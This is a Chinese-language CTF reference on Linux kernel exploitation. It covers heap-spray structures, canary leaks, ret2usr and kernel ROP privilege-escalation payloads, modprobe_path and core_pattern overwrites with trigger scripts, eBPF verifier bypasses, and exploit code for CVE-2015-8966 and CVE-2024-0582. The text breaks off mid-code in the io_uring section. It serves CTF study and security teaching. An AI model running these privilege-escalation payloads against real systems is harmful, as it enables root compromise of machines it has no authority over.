# CTF Pwn - Linux 内核利用

## 目录
- [环境搭建与信息收集](#environment-setup-and-recon)
  - [QEMU 调试环境](#qemu-debug-environment)
  - [提取 vmlinux](#extracting-vmlinux)
  - [内核配置检查](#kernel-config-checks)
  - [FGKASLR 检测](#fgkaslr-detection)
- [用于堆喷射的内核结构](#useful-kernel-structures-for-heap-spray)
  - [tty_struct（kmalloc-1024）](#tty_struct-kmalloc-1024)
  - [tty_file_private（kmalloc-32）](#tty_file_private-kmalloc-32)
  - [poll_list（kmalloc-32 到 1024）](#poll_list-kmalloc-32-to-1024)
  - [user_key_payload（kmalloc-32 到 1024）](#user_key_payload-kmalloc-32-to-1024)
  - [setxattr 临时缓冲区（kmalloc-32 到 1024）](#setxattr-temporary-buffer-kmalloc-32-to-1024)
  - [seq_operations（kmalloc-32）](#seq_operations-kmalloc-32)
  - [subprocess_info（kmalloc-128）](#subprocess_info-kmalloc-128)
- [内核栈溢出与 Canary 泄露](#kernel-stack-overflow-and-canary-leak)
- [提权原语](#privilege-escalation-primitives)
  - [ret2usr（无 SMEP/SMAP）](#ret2usr-no-smepsmap)
  - [使用 prepare_kernel_cred / commit_creds 的内核 ROP](#kernel-rop-with-prepare_kernel_cred--commit_creds)
  - [保存与恢复用户态状态](#saving-and-restoring-userland-state)
- [覆盖 modprobe_path](#modprobe_path-overwrite)
  - [技术概览](#technique-overview)
  - [无泄露爆破](#bruteforce-without-leak)
  - [检查 CONFIG_STATIC_USERMODEHELPER](#checking-config_static_usermodehelper)
- [覆盖 core_pattern](#core_pattern-overwrite)
- [通过 kmalloc 大小不匹配实现内核堆溢出（PlaidCTF 2013）](#kernel-heap-overflow-via-kmalloc-size-mismatch-plaidctf-2013)
- [eBPF 验证器绕过利用（UIUCTF 2021、D^3CTF 2022）](#ebpf-verifier-bypass-exploitation-uiuctf-2021-d3ctf-2022)
- [通过 I/O 端口 hypercall 实现用户-内核-Hypervisor 链（HITCON 2018）](#user-kernel-hypervisor-chain-via-io-port-hypercalls-hitcon-2018)
- [通过 ACPI DSDT shellcode 注入提权（hxp 2018）](#acpi-dsdt-shellcode-injection-for-privilege-escalation-hxp-2018)
- [ARM fcntl64 set_fs() CVE-2015-8966 管道外带（Insomnihack 2019）](#arm-fcntl64-set_fs-cve-2015-8966-pipe-exfil-insomnihack-2019)
- [io_uring PBUF_RING 释放后使用 —— CVE-2024-0582（KernelCTF 2024）](#io_uring-pbuf_ring-use-after-free--cve-2024-0582-kernelctf-2024)
关于 tty_struct kROP（内核 Return-Oriented Programming）、userfaultfd 竞争稳定化、SLUB 内部机制、cross-cache 攻击以及 DiceCTF 2026 内核模式，见 [kernel-techniques.md](kernel-techniques.md)。

关于保护绕过技术（KASLR、FGKASLR、KPTI、SMEP、SMAP）、GDB 调试、initramfs 工作流以及利用模板，见 [kernel-bypass.md](kernel-bypass.md)。

---

## 环境搭建与信息收集

**关键洞察：** 在编写任何利用脚本之前，先检查 QEMU 启动脚本中启用了哪些缓解措施（`smep`、`smap`、`kpti`、`kaslr`）以及 `oops=panic` 标志。这些决定了哪些利用技术可用。初次调试时禁用所有缓解措施，然后逐个重新启用。

### QEMU 调试环境

用于内核题目调试的标准 QEMU 启动脚本：

```bash
qemu-system-x86_64 \
  -kernel ./bzImage \
  -initrd ./rootfs.cpio \
  -nographic \
  -monitor none \
  -cpu qemu64 \
  -append "console=ttyS0 nokaslr panic=1" \
  -no-reboot \
  -s \
  -m 256M
```

- `-s` 在 1234 端口启用 GDB（`target remote :1234`）
- `-append "nokaslr"` 在调试时禁用 KASLR
- 检查 QEMU 脚本中是否有：`smep`、`smap`、`kaslr`、`oops=panic`、`kpti=1`
- 如果没有 `oops=panic`，内核 oops 只会杀死出错进程（可利用它通过 dmesg 泄露信息）

通过修改启动脚本**在初次调试时禁用缓解措施**：
```bash
-append "console=ttyS0 nokaslr nopti nosmep nosmap quiet panic=1"
-cpu kvm64   # instead of kvm64,+smep,+smap
```

### 提取 vmlinux

**从 bzImage 提取 vmlinux：**
```bash
# Use extract-vmlinux.sh from Linux kernel source (scripts/extract-vmlinux)
./extract-vmlinux ./bzImage > vmlinux

# Extract ROP gadgets
ROPgadget --binary ./vmlinux > gadgets.txt
```

### 内核配置检查

| 配置 | 作用 | 检查方法 |
|--------|--------|-------------|
| SMEP/SMAP/KASLR/KPTI | CPU 级缓解措施 | 检查 QEMU 运行脚本的 `-cpu` 和 `-append` 标志 |
| FGKASLR | 按函数随机化 | `readelf -S vmlinux` 的 section 数量（见下文） |
| `SLAB_FREELIST_RANDOM` | 随机化 freelist 顺序 | 连续分配不再相邻 |
| `SLAB_FREELIST_HARDEN` | XOR 混淆的空闲指针 | 在 GDB 中检查 freelist 指针 |
| `STATIC_USERMODEHELPER` | 阻止覆盖 `modprobe_path` | 反汇编 `call_usermodehelper_setup` |
| `KALLSYMS_ALL` | `.data` 符号出现在 `/proc/kallsyms` 中 | `grep modprobe_path /proc/kallsyms` |
| `CONFIG_USERFAULTFD` | 启用 userfaultfd 系统调用 | 尝试调用；禁用 = -ENOSYS |
| eBPF（extended Berkeley Packet Filter）JIT | JIT 编译的 BPF 过滤器 | `cat /proc/sys/net/core/bpf_jit_enable`（0=关闭，1=开启，2=调试） |

检查 oops 行为：
- `oops=panic`（位于 QEMU `-append` 中）-> oops 会导致完整内核 panic
- 没有它 -> oops 只杀死出错进程；dmesg 可能泄露 stack/heap/kbase 指针

### FGKASLR 检测

Fine-Grained KASLR 独立随机化每个函数。通过统计 ELF section 数量来检测：

```bash
readelf -S vmlinux | tail -5
# FGKASLR disabled: ~30 sections
# FGKASLR enabled:  36000+ sections (one per function)

file vmlinux
# FGKASLR enabled: "too many section (36140)"
```

---

## 用于堆喷射的内核结构

这些结构从标准的 `kmalloc` 缓存中分配，并且可由用户态控制。用它们填充已释放的槽位，以进行 UAF 利用或泄露内核指针。

**关键洞察：** 匹配漏洞对象的 `kmalloc` 缓存大小以选择正确的喷射结构。对于 kmalloc-32，使用 `seq_operations` 或 `tty_file_private`；对于 kmalloc-1024，使用 `tty_struct`；对于可变大小（32-1024），使用 `poll_list`、`user_key_payload` 或 `setxattr`。

| 结构 | 缓存 | 分配触发 | 释放触发 | 用途 |
|-----------|-------|---------------|--------------|-----|
| `tty_struct` | kmalloc-1024 | `open("/dev/ptmx")` | `close(fd)` | kbase 泄露、RIP 劫持 |
| `tty_file_private` | kmalloc-32 | `open("/dev/ptmx")` | `close(fd)` | kheap 泄露（指向 `tty_struct`） |
| `poll_list` | kmalloc-32~1024 | `poll(fds, nfds, timeout)` | `poll()` 返回 | kheap 泄露、任意释放（arbitrary free） |
| `user_key_payload` | kmalloc-32~1024 | `add_key()` | `keyctl_revoke()`+GC | 任意值写入 |
| `setxattr` 缓冲区 | kmalloc-32~1024 | `setxattr()` | 同一调用路径 | 瞬时任意值写入 |
| `seq_operations` | kmalloc-32 | `open("/proc/self/stat")` | `close(fd)` | kbase 泄露、RIP 劫持 |
| `subprocess_info` | kmalloc-128 | 内核内部 | 内核内部 | kbase 泄露、RIP 劫持 |

### tty_struct（kmalloc-1024）

在 `open("/dev/ptmx")` 时分配，在 `close()` 时释放。大小：0x2B8 字节。

```c
struct tty_struct {
    int magic;                    // +0x00: must be 0x5401 (paranoia check)
    struct kref kref;             // +0x04: reference count
    struct device *dev;           // +0x08
    struct tty_driver *driver;    // +0x10: must be valid kheap pointer
    const struct tty_operations *ops; // +0x18: vtable pointer -> kbase leak
    // ...
};
```

- **kbase 泄露：** 读取 `tty_struct.ops` —— 它指向 `ptm_unix98_ops`（或类似符号），位于内核 `.data` 中
- **RIP 劫持：** 用指向伪造 vtable 的指针覆盖 `tty_struct.ops`，然后 `ioctl()` 会调用 `tty->ops->ioctl()`
- **magic** 必须保持为 `0x5401`，否则 `tty_ioctl()` 会立即返回（paranoia 检查）
- **driver** 必须是有效的内核堆指针，否则内核会 oops

### tty_file_private（kmalloc-32）

与 `tty_struct` 一起在 `tty_alloc_file()` 中分配。大小：0x20 字节。

```c
struct tty_file_private {
    struct tty_struct *tty;   // +0x00: pointer to tty_struct in kmalloc-1024
    struct file *file;        // +0x08
    struct list_head list;    // +0x10
};
```

- **kheap 泄露：** 读取 `tty_file_private.tty` 以获取 `kmalloc-1024` 中的地址

### poll_list（kmalloc-32 到 1024）

在 `poll()` 期间分配，当 `poll()` 完成时释放（定时器到期或事件触发）。缓存大小取决于所轮询的 fd 数量。

```c
struct poll_list {
    struct poll_list *next;   // +0x00: linked list pointer
    int len;                  // +0x08: number of entries
    struct pollfd entries[];  // +0x0C: variable-length array
};
```

- **任意释放：** 覆盖 `poll_list.next` -> 当 `poll()` 结束时，它会释放链表中的所有条目，包括被破坏的指针 -> 对任意地址的 UAF

### user_key_payload（kmalloc-32 到 1024）

通过 `add_key()` 系统调用分配。缓存大小取决于 `data` 长度。

```c
struct user_key_payload {
    struct callback_head rcu;     // +0x00: 16 bytes, untouched until init
    unsigned short datalen;       // +0x10
    char data[];                  // +0x18: user-controlled content
};
```

- 前 16 字节在 GC 回调之前未初始化 —— 结合 UAF 可泄露残留的堆数据
- 释放需要 `keyctl_revoke()` 然后等待 GC
- 被默认的 Docker seccomp profile 阻止

### setxattr 临时缓冲区（kmalloc-32 到 1024）

`setxattr("file", "user.x", data, size, XATTR_CREATE)` 会分配一个缓冲区，复制用户数据，然后在同一调用路径中释放它。

- **瞬时写入：** 结合未初始化的结构体向已释放的块中写入任意值
- 不能用于持久喷射（会立即被释放）
- 传给 `setxattr()` 的文件必须存在 —— 当利用脚本在非预期目录中运行时这是常见陷阱

### seq_operations（kmalloc-32）

打开 `/proc/self/stat`（或类似的 seq_file）时分配。包含可用于 kbase 泄露的函数指针。

### subprocess_info（kmalloc-128）

带有函数指针的内核内部结构体。在特定场景下可用于 kbase 泄露和 RIP 劫持。

---

## 内核栈溢出与 Canary 泄露

带有漏洞读写处理程序的内核模块通常允许栈缓冲区溢出。其利用模式与用户态栈溢出类似，但需要针对内核的寄存器状态管理。

**通过超大读取泄露 Canary（hxp CTF 2020）：**

有漏洞的 `hackme_read()` 从 32 元素的栈数组 `tmp[32]` 复制数据，但允许读取多达 0x1000 字节 —— 泄露栈 canary 以及缓冲区之外的内核代码指针。

```c
unsigned long leak[40];
int fd = open("/dev/hackme", O_RDWR);

// Read beyond stack buffer to leak canary + kernel pointers
read(fd, leak, sizeof(leak));

// Stack layout: tmp[32] at rbp-0x98, canary at rbp-0x18
// Canary at index 16 (offset 0x80 from buffer start)
unsigned long cookie = leak[16];

// Kernel text pointer at index 38 -> compute KASLR base
unsigned long kernel_base = (leak[38] & 0xffffffffffff0000);
long kaslr_offset = kernel_base - 0xffffffff81000000;
```

**栈溢出 payload 结构：**

```c
unsigned long payload[50];
int off = 16;                    // offset to canary position
payload[off++] = cookie;         // canary
payload[off++] = 0x0;            // padding (rbx)
payload[off++] = 0x0;            // padding (r12)
payload[off++] = 0x0;            // saved rbp
payload[off++] = rop_start;      // return address -> ROP chain
// ... ROP chain follows ...
write(fd, payload, sizeof(payload));
```

**基于 ioctl 的大小检查绕过（K3RN3LCTF 2021）：**

有些模块用全局 `MaxBuffer` 变量限制写入长度，而该变量本身可通过 `ioctl()` 控制：

```c
// Vulnerable pattern in module:
// swrite() checks: if (MaxBuffer < user_size) return -EFAULT;
// sioctl() with cmd 0x20: MaxBuffer = (int)arg;  <- attacker-controlled

// Exploit: increase MaxBuffer before overflow
int fd = open("/proc/pwn_device", O_RDWR);
ioctl(fd, 0x20, 300);            // set MaxBuffer to 300 (buffer is only 128)
write(fd, overflow_payload, 300); // now passes size check -> stack overflow
```

**关键洞察：** 内核栈 canary 的工作方式与用户态 canary 完全相同。复制字节数超过缓冲区大小的有漏洞读处理程序会泄露 canary 和保存的寄存器，包括用于绕过 KASLR 的内核代码指针。留意修改用于边界检查的全局变量的 `ioctl` 处理程序 —— 它们常常能绕过写入大小限制。

---

## 提权原语

### ret2usr（无 SMEP/SMAP）

当 SMEP 和 SMAP 禁用时，内核可以直接执行用户态代码并访问用户态内存。将 RIP 劫持到调用 `prepare_kernel_cred(0)` 和 `commit_creds()` 的用户态函数。

```c
// Addresses from /proc/kallsyms (or leak)
unsigned long prepare_kernel_cred = 0xffffffff814c67f0;
unsigned long commit_creds       = 0xffffffff814c6410;

// Saved userland state for iretq return
unsigned long user_cs, user_ss, user_sp, user_rflags, user_rip;

void privesc() {
    __asm__(".intel_syntax noprefix;"
        "movabs rax, %[prepare_kernel_cred];"
        "xor rdi, rdi;"        // prepare_kernel_cred(NULL) -> init cred
        "call rax;"
        "mov rdi, rax;"        // commit_creds(new_cred)
        "movabs rax, %[commit_creds];"
        "call rax;"
        "swapgs;"              // restore GS base for userland
        "mov r15, %[user_ss];   push r15;"
        "mov r15, %[user_sp];   push r15;"
        "mov r15, %[user_rflags]; push r15;"
        "mov r15, %[user_cs];   push r15;"
        "mov r15, %[user_rip];  push r15;"
        "iretq;"               // return to userland as root
        ".att_syntax;"
        : : [prepare_kernel_cred] "r"(prepare_kernel_cred),
            [commit_creds] "r"(commit_creds),
            [user_ss] "r"(user_ss), [user_sp] "r"(user_sp),
            [user_rflags] "r"(user_rflags),
            [user_cs] "r"(user_cs), [user_rip] "r"(user_rip));
}
```

`privesc()` 返回用户态后，进程拥有 root 凭据。调用 `system("/bin/sh")` 获取 root shell。

### 使用 prepare_kernel_cred / commit_creds 的内核 ROP

当 SMEP 启用时，构建内核 ROP 链来调用 `prepare_kernel_cred(0)` -> 将结果传给 `commit_creds()` -> 返回用户态。

```c
// Find gadgets: ropr --no-uniq -R "^pop rdi; ret;|^mov rdi, rax" ./vmlinux
unsigned long pop_rdi_ret = 0xffffffff81006370;
unsigned long mov_rdi_rax_pop1_ret = 0xffffffff816bf740; // mov rdi, rax; ...; pop rbx; ret
unsigned long swapgs_pop1_ret = 0xffffffff8100a55f;      // swapgs; pop rbp; ret
unsigned long iretq = 0xffffffff8100c0d9;

unsigned long payload[50];
int off = 16;   // canary offset
payload[off++] = cookie;
payload[off++] = 0;           // rbx
payload[off++] = 0;           // r12
payload[off++] = 0;           // rbp

// ROP chain: prepare_kernel_cred(0) -> commit_creds(result)
payload[off++] = pop_rdi_ret;
payload[off++] = 0x0;                      // rdi = NULL
payload[off++] = prepare_kernel_cred;
payload[off++] = mov_rdi_rax_pop1_ret;     // rdi = rax (new cred)
payload[off++] = 0x0;                      // pop rbx padding
payload[off++] = commit_creds;

// Return to userland
payload[off++] = swapgs_pop1_ret;
payload[off++] = 0x0;                      // pop rbp padding
payload[off++] = iretq;
payload[off++] = user_rip;                 // spawn_shell
payload[off++] = user_cs;                  // 0x33
payload[off++] = user_rflags;
payload[off++] = user_sp;
payload[off++] = user_ss;                  // 0x2b
```

**关键 gadget：`mov rdi, rax`** —— 用于把 `prepare_kernel_cred()` 的返回值（在 RAX 中）传给 `commit_creds()`（期望参数在 RDI 中）。搜索类似 `mov rdi, rax; ... ; ret` 的变体，它们可能覆盖其他寄存器。

**工具：** 对于大型内核镜像，`ropr` 比 ROPgadget 更快：
```bash
ropr --no-uniq -R "^pop rdi; ret;|^mov rdi, rax|^swapgs|^iretq" ./vmlinux
```

### 保存与恢复用户态状态

在触发内核利用之前，保存用户态寄存器状态以供 `iretq` 返回使用：

```c
unsigned long user_cs, user_ss, user_sp, user_rflags, user_rip;

void save_userland_state() {
    __asm__(".intel_syntax noprefix;"
        "mov %[cs], cs;"
        "mov %[ss], ss;"
        "mov %[sp], rsp;"
        "pushf; pop %[rflags];"
        ".att_syntax;"
        : [cs] "=r"(user_cs), [ss] "=r"(user_ss),
          [sp] "=r"(user_sp), [rflags] "=r"(user_rflags));
    user_rip = (unsigned long)spawn_shell;  // function to call after return
}

void spawn_shell() {
    if (getuid() == 0) {
        printf("[+] root!\n");
        system("/bin/sh");
    } else {
        printf("[-] privesc failed\n");
        exit(1);
    }
}
```

**寄存器值（x86_64 用户态）：**
- `CS` = 0x33（64 位用户代码段）
- `SS` = 0x2b（64 位用户栈段）
- `RSP` = 当前用户态栈指针
- `RFLAGS` = 当前标志寄存器
- `RIP` = 利用后函数的地址（例如 `spawn_shell`）

---

## 覆盖 modprobe_path

### 技术概览

用攻击者控制的脚本路径覆盖全局 `modprobe_path` 变量（默认：`"/sbin/modprobe"`）。当内核遇到未知格式的二进制时，会以 root 身份执行 `modprobe_path`。

**要求：**
1. 任意地址写（AAW）以覆盖 `modprobe_path`
2. 能够创建两个文件：一个畸形二进制和一个恶意脚本
3. `CONFIG_STATIC_USERMODEHELPER` 被禁用

**步骤：**

```bash
# 1. Write evil script
echo '#!/bin/sh' > /tmp/evil.sh
echo 'cat /flag > /tmp/output' >> /tmp/evil.sh
echo 'chmod 777 /tmp/output' >> /tmp/evil.sh
chmod +x /tmp/evil.sh

# 2. Overwrite modprobe_path with "/tmp/evil.sh" using your AAW primitive

# 3. Create and execute a malformed binary (non-printable first 4 bytes)
echo -ne '\xff\xff\xff\xff' > /tmp/trigger
chmod +x /tmp/trigger
/tmp/trigger

# 4. Read the flag
cat /tmp/output
```

**工作原理：** `execve()` -> `search_binary_handler()` -> 没有格式匹配 -> `request_module("binfmt-XXXX")` -> `call_modprobe()` -> 以 root 身份执行 `modprobe_path`。

**关键洞察：** 触发二进制的前 4 个字节必须不可打印（非 ASCII 且不含 tab/换行）。如果它们是可打印字符，内核会跳过 `request_module()` 调用。

### 无泄露爆破

在 KASLR 下 `modprobe_path` 只有 1 字节熵（随机化的页偏移）。借助 AAW，可以爆破该地址：

```python
# modprobe_path base address (from debugging without KASLR)
MODPROBE_BASE = 0xffffffff8265ff00
# Under KASLR, only the 0x65 byte varies
# Try 256 offsets
for byte_guess in range(256):
    addr = (MODPROBE_BASE & ~0xFF0000) | (byte_guess << 16)
    write_string(addr, "/tmp/evil.sh")
    trigger_modprobe()
```

### 检查 CONFIG_STATIC_USERMODEHELPER

如果启用，`call_usermodehelper_setup()` 会忽略 `modprobe_path` 并使用硬编码的常量。

**通过反汇编检测：**

```bash
# 1. Get function address
cat /proc/kallsyms | grep call_usermodehelper_setup

# 2. Set GDB breakpoint and trigger
echo -ne '\xff\xff\xff\xff' > /tmp/nirugiri && chmod +x /tmp/nirugiri && /tmp/nirugiri

# 3. In GDB, disassemble and check:
# NOT set: rdi saved into r14 at +9, used at +127 -> modprobe_path passed through
# SET: immediate constant at +122 instead of r14 -> 1st arg (modprobe_path) ignored
```

**设置时：** `sub_info->path = CONFIG_STATIC_USERMODEHELPER_PATH`（常量）。覆盖 `modprobe_path` 不会生效。需要寻找其他 LPE 技术。

---

## 覆盖 core_pattern

`modprobe_path` 的替代方案。用管道命令覆盖 `/proc/sys/kernel/core_pattern`（或内部的 `core_pattern` 变量）。当进程崩溃时，内核会以 root 身份执行指定命令来处理 core dump。

```bash
# core_pattern with pipe: first char '|' means execute as command
# Overwrite core_pattern to: "|/tmp/evil.sh"
# Then crash a process to trigger
```

**查找偏移：** `core_pattern` 不会通过 `/proc/kallsyms` 导出，除非启用 `CONFIG_KALLSYMS_ALL`。查找方法：

1. 在 `override_creds()`（由 `do_coredump()` 调用）上设置断点
2. 使一个进程崩溃：`int main() { ((void(*)())0)(); }`
3. `override_creds` 返回后反汇编 —— 查找从数据地址加载的 `movzx`
4. 该地址就是 `core_pattern`

**关键洞察：** `core_pattern` 是 `modprobe_path` 的替代方案，适用于 `CONFIG_STATIC_USERMODEHELPER` 阻止 modprobe 的情况。将其覆盖为 `|/tmp/evil.sh` 并使任意进程崩溃即可触发 root 命令执行。查找该地址需要在故意崩溃期间在 `override_creds` 上设置 GDB 断点，因为 `core_pattern` 并不总是导出在 `/proc/kallsyms` 中。

```text
(gdb) finish
(gdb) x/5i $rip
=> 0xffffffff811b1e98:  movzx r13d, BYTE PTR [rip+0xcfec80]  # 0xffffffff81eb0b20
(gdb) x/s 0xffffffff81eb0b20
0xffffffff81eb0b20: "core"
```

---

## 通过 kmalloc 大小不匹配实现内核堆溢出（PlaidCTF 2013）

**模式：** 内核模块分配 `kmalloc(content_length)`，但复制 `0x40 + content_length` 字节（header + body），造成 0x40 字节的堆溢出到相邻的 slab 对象。

```c
// Vulnerable pattern in kernel HTTP handler:
buf = kmalloc(content_length, GFP_KERNEL);
memcpy(buf, http_header, 0x40);           // 0x40 bytes of header
memcpy(buf + 0x40, body, content_length); // Overflow!
```

**利用：**
1. **Slab 喷射：** 打开 1021 个文件描述符（`open("/dev/kmalloc_target")`）填满 kmalloc-256 slab 缓存
2. **制造空洞：** 关闭 3 个文件以在 slab 中为溢出分配制造空隙
3. **触发溢出：** 发送带有溢出到相邻 `struct file` 的 body 的 HTTP 请求
4. **破坏 `f_op`：** 覆盖 `f_op`（文件操作）指针，它位于相邻的 `struct file` 中，以重定向函数指针
5. **劫持 write 处理程序：** `f_op->write` 现在指向攻击者控制的地址 → `commit_creds(prepare_kernel_cred(0))`

**关键洞察：** `struct file` 位于 kmalloc-256 并包含 `f_op`（函数指针表）。将 `f_op` 破坏为伪造的 vtable 即可控制任何文件操作（`read`、`write`、`ioctl`）。攻击者通过被破坏的文件描述符触发被劫持的操作。

---

## eBPF 验证器绕过利用（UIUCTF 2021、D^3CTF 2022）

利用 eBPF 验证器的静态分析与运行时行为之间的不匹配，实现任意内核读/写。

```c
// Pattern: Verifier tracks register states differently from hardware
// Example: Right-shift desynchronization (D^3CTF 2022)
// Verifier thinks: shr reg, 64 -> reg = 0
// Hardware does:   shr reg, 64 -> reg = original_value (shift >= width = undefined)

// Step 1: Create desynchronized register
BPF_ALU64_IMM(BPF_RSH, BPF_REG_7, 64),  // verifier: R7=0, runtime: R7=1

// Step 2: Use desync to bypass ALU sanitizer
BPF_ALU64_IMM(BPF_MUL, BPF_REG_7, offset),  // verifier: 0*offset=0, runtime: 1*offset=offset

// Step 3: Add to map pointer for OOB access
BPF_ALU64_REG(BPF_ADD, BPF_REG_0, BPF_REG_7),  // verifier allows (adding 0)
// Runtime: map_ptr + offset -> arbitrary kernel memory access

// Step 4: Read/write kernel memory, overwrite modprobe_path or cred struct
```

```bash
# eBPF exploitation workflow:
# 1. Find verifier vs runtime mismatch (RSH, bounds tracking, helper params)
# 2. Create register with verifier_value != runtime_value
# 3. Use desync register to bypass pointer arithmetic checks
# 4. Achieve arbitrary read via map value OOB
# 5. Leak kernel base from adjacent slab objects
# 6. Arbitrary write to modprobe_path or current->cred

# Helper function overflow variant (d3bpf-v2):
# bpf_skb_load_bytes(skb, offset, stack_buf, len)
# Verifier checks len <= 512, but desync makes runtime len huge
# Stack buffer overflow -> ROP to commit_creds(init_cred)

# KASLR bypass via eBPF:
# Trigger controlled oops -> dmesg leaks kernel addresses
# Or: read adjacent slab objects containing kernel pointers
```

**关键洞察：** eBPF 验证器 bug 会在静态分析与运行时之间制造“类型混淆”。模式总是：(1) 找到验证器预测与硬件行为不同的操作，(2) 放大差异以产生有用的偏移，(3) 加到 map 指针上进行内核内存访问。检查内核 changelog 中的 eBPF 验证器补丁 —— 每个补丁都暗示此前存在可被利用的 bug。

另见：[kernel-techniques.md](kernel-techniques.md) 以了解其他内核利用技术。

---

## 通过 I/O 端口 hypercall 实现用户-内核-Hypervisor 链（HITCON 2018）

**模式：** 一个三层题目（user.elf → kernel.bin → hypervisor）通过 kernel.bin 中实施的白名单限制来自用户态的直接 hypercall。攻击者 (1) 破坏一个 RPN 计算器用户态程序，向其 GOT 写入任意字节；(2) 利用该写入突破到内核态；(3) 从内核态直接执行 `out dx, eax` 作用于 I/O 端口 `0x8000..0x80FF` 来发起 hypercall，hypervisor 将其作为系统调用分派来处理。最后的转折：hypervisor 只接受已经存在于内核内存中的字符串，因此故意让 `open()` 系统调用失败，用目标路径填充内核缓冲区，然后用该缓冲区地址重新调用 hypercall。

```asm
; Kernel-mode stub running inside kernel.bin after the pivot
mov dx, 0x8000 + 5          ; I/O port = base + syscall_number (here: open)
mov eax, <kernel_buffer>    ; pointer that lives in kernel memory
out dx, eax                 ; hypervisor reads from the port as an arg

mov dx, 0x8000 + 0          ; syscall 0 = read
mov eax, flag_buffer
out dx, eax
```

```python
# User-mode payload that pivots into kernel.bin via GOT overwrite
from pwn import *
io = remote("challenge.hitcon", 1337)

# 1. RPN-calc overwrites got['strtol'] with a kernel gadget that calls the
#    privileged hypercall stub.
payload = rpn_overwrite(target="strtol",
                        value=kernel_gadget_address)
io.sendline(payload)

# 2. Kernel stub runs the I/O-port sequence above and writes the flag back.
io.recvuntil(b"flag{")
log.success(b"flag{" + io.recvuntil(b"}"))
```

**关键洞察：** 题目堆叠的特权环越多，弄清*数据必须存在于何处*与*代码必须在何处运行*就越重要。HITCON Abyss 对用户态 hypercall 实施了内核白名单，但内核代码本身仍然可以直接操作 hypervisor 端口。同样的模式在真实的 VM 逃逸中反复出现：一个 guest 内核原语加上一次 I/O 端口写入就能到达 VMM，而无需经过 guest 自己的系统调用表。当攻击 `kvm_guest_enter` 风格的 hypervisor 时，寻找 VMM 捕获的内存映射 I/O 区域或端口范围 —— 它们是伪装的 hypercall，且往往缺少正式 hypercall 接口所要求的参数清洗。

**参考：** HITCON CTF 2018 —— Abyss I & II，题解 11918、11919、11933、11934、11937、11938

---

## 通过 ACPI DSDT shellcode 注入提权（hxp 2018）

**模式：** "Green Computing" 风格的题目会使用攻击者可控的 ACPI 表启动内核。将 shellcode 嵌入 DSDT 的 `OperationRegion(SystemMemory, ...)` 中，并在启动时通过 `Field` 写入将其写入内核内存。修补诸如 `commit_creds` 之类的目标，使后续任何 setuid 调用都会提升权限。

```asl
OperationRegion (PWDN, SystemMemory, 0x1241000, 0x400)
Field (PWDN, AnyAcc, NoLock, Preserve) { JMPA, 0x400 }
JMPA = Buffer () { 0x41, 0x55, 0x41, 0x54, 0x48, /* shellcode */ }

OperationRegion (NISC, SystemMemory, 0x104ac24, 96)
Field (NISC, AnyAcc, NoLock, Preserve) { NICD, 768 }
NICD = Buffer () { 0x48, 0xc7, 0xc0, /* patched commit_creds prologue */ }
```

**关键洞察：** ACPI AML 在正常内核保护生效之前就以直接物理内存访问的方式运行。当题目允许你提供 DSDT/SSDT 字节时，`SystemMemory` `OperationRegion` 是比大多数显式内核 bug 更强大的内核写原语。

**参考：** hxp CTF 2018 —— Green Computing 1-2，题解 12550+

---

## ARM fcntl64 set_fs() CVE-2015-8966 管道外带（Insomnihack 2019）

**模式：** Bug：ARM Linux 上的 `fcntl64` 设置了 `KERNEL_DS`（通过 `set_fs()`）却从未恢复。利用：fork 一个调用 `fcntl64` 的子进程，然后让子进程通过管道写出任意内核地址；父进程读回管道。直接读取 MMU 区域会 panic，因此管道充当安全的中间层。

```c
if (fork() == 0) {
    trigger_fcntl64_bug();                // now at KERNEL_DS
    write(pipe_w, (void*)kernel_addr, N); // unchecked kernel read
    _exit(0);
}
read(pipe_r, leak, N);                    // parent gets kernel memory
```

泄露 cred 结构体后，原地将 `uid/gid/euid/egid = 0` 改写并调用 `getuid()` 确认 root。

**关键洞察：** 缺少 `set_fs(USER_DS)` 恢复是一行代码的 bug，却能赋予对内核地址的无限制 copy_from/to_user。将危险的读取包装在管道中，使内核复制循环永远不会直接触碰禁止的 MMU 区域。

**参考：** Insomnihack teaser 2019 —— 1118daysober，题解 12903

---

## io_uring PBUF_RING 释放后使用 —— CVE-2024-0582（KernelCTF 2024）

**漏洞：** `io_uring` 缓冲区环注册（`IORING_REGISTER_PBUF_RING` / `IORING_UNREGISTER_PBUF_RING`）错误地处理了 `io_buffer_list` / `io_buffer` 对象的生命周期。注销操作会在在途的 `PROVIDE_BUFFERS` 请求仍持有引用时释放该环，导致 UAF。2024 年 2 月修复（`io_uring: fix UAF on pbuf ring`）。

**关键区别 —— PBUF_RING（内核注册）vs 用户态 SQE：**

| 方面 | PBUF_RING（`IORING_REGISTER_PBUF_RING`） | 用户态 SQE（`IORING_OP_PROVIDE_BUFFERS`） |
|--------|------------------------------------------|---------------------------------------------|
| 后备存储 | 内核分配的 `io_buffer_list`，通过 `io_uring_register()` 注册；内核跟踪引用计数 | 用户态映射的 SQ ring；条目是原始的 `struct io_uring_sqe`，通过 `copy_from_user()` 复制 |
| 生命周期 | 由 `io_buffer_list.ref` 管理 —— 必须存活到所有 `provide_buffers` 完成 | 短暂的 —— SQE 在 `io_submit_sqe()` 中同步消费 |
| Bug 面 | `io_unregister_pbuf_ring()` 丢弃 `bl->ref` 并 `kfree(bl)`，却不等待仍持有引用的待处理 `IORING_OP_PROVIDE_BUFFERS`，它们仍会解引用 `bl->buf_ring` | 不受影响 —— SQE 是栈上复制的；没有持久指针 |
| 利用路径 | 注册 PBUF_RING → 喷射 `PROVIDE_BUFFERS`，使其阻塞在 `io_buffer` 上 → 注销环（UAF 释放）→ 用受控数据重新分配 `bl` → 完成被阻塞的请求 → 内核将攻击者控制的 `bid`/`resv` 写入已释放的 `io_buffer` → 类型混淆 / ROP | 无法重新分配 SQE ring 条目；没有 UAF 原语 |

**利用模式（KernelCTF 2024）：**

```c
// 1. Register a PBUF_RING of size 0x1000
struct io_uring_params p = {};
int ring_fd = io_uring_setup(8, &p);
struct io_uring_buf_ring *br;
posix_memalign((void**)&br, 4096, 4096);
io_uring_register_buf_ring(ring_fd, &(struct io_uring_buf_reg){
    .ring_addr = (unsigned long)br,
    .ring_entries = 16,
    .bgid = 1,
});

// 2. Spray blocking PROVIDE_BUFFERS that pin the ring
for (int i = 0; i < 16; i++) {
    struct io_uring_sqe *sqe = &sqes[i];
    io_uring_prep_provide_buffers(sqe, br, 0, 16, 1, 0);
    sqe->flags |= IOSQE_IO_LINK; // keep request pending
}
io_uring_submit(ring_fd);

// 3. Unregister while requests are still in-flight → UAF free of io_buffer_list
io_uring_unregister_buf_ring(ring_fd, 1); // kfree(bl) but sqes still reference bl->bufs

